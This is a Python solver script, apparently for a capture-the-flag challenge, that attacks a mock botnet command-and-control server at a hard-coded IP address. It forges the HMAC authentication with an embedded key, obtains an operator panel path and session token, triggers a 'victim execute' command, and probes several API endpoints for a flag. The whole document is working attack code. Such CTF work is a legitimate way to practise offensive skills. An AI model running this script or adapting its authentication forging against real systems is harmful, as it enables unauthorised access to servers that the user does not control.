#!/usr/bin/env python3
import hashlib, hmac, json, re, subprocess, time
C = 'http://89.108.116.126:8104'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0'
KEY = bytes.fromhex('584453851f29430a4b3310a1287c59549e37d4ceb305a50b685515d2ef62bc10')
FLAG = re.compile(r'CTF365\{[^}]{1,200}\}')

def req(method, path, obj=None, form=None, token=None):
    cmd = ['curl', '-sS', '-m', '20', '-A', UA, '-X', method, C + path, '-H', 'Accept: application/json,*/*']
    if token: cmd += ['-H', 'Authorization: Bearer ' + token]
    if obj is not None: cmd += ['-H', 'Content-Type: application/json', '-d', json.dumps(obj)]
    if form is not None: cmd += ['-H', 'Content-Type: application/x-www-form-urlencoded', '--data', form]
    return subprocess.run(cmd, capture_output=True, text=True).stdout

reg = json.loads(req('POST', '/api/register', {'bot_id': 'tb01'}))
ch = reg['challenge']
auth = json.loads(req('POST', '/api/auth', {'bot_id': 'tb01', 'challenge': ch,
                  'response': hmac.new(KEY, bytes.fromhex(ch), hashlib.sha256).hexdigest()}))
panel, tok = auth['operator_panel'], auth['session_token']
req('POST', panel + '/victim/tb01/execute', form='cmd_id=0x42')
time.sleep(0.6)

tries = [
    ('GET', '/api/command?bot_id=tb01', None),
    ('GET', '/api/command/tb01', None),
    ('POST', '/api/command', {'bot_id': 'tb01'}),
    ('POST', '/api/command', {'bot_id': 'tb01', 'status': 'ready'}),
    ('GET', '/api/data?bot_id=tb01', None),
    ('POST', '/api/data', {'bot_id': 'tb01', 'status': 'ready'}),
    ('POST', '/api/result', {'bot_id': 'tb01', 'cmd': '0x42', 'data': {'status': 'success', 'message': 'ACK'}}),
    ('GET', '/api/result?bot_id=tb01', None),
]
for method, path, obj in tries:
    o = req(method, path, obj=obj, token=tok)
    hits = FLAG.findall(o)
    print(f'{method} {path} -> {o[:220]}')
    if hits:
        for h in hits: print('!!! ФЛАГ:', h)
    time.sleep(0.4)
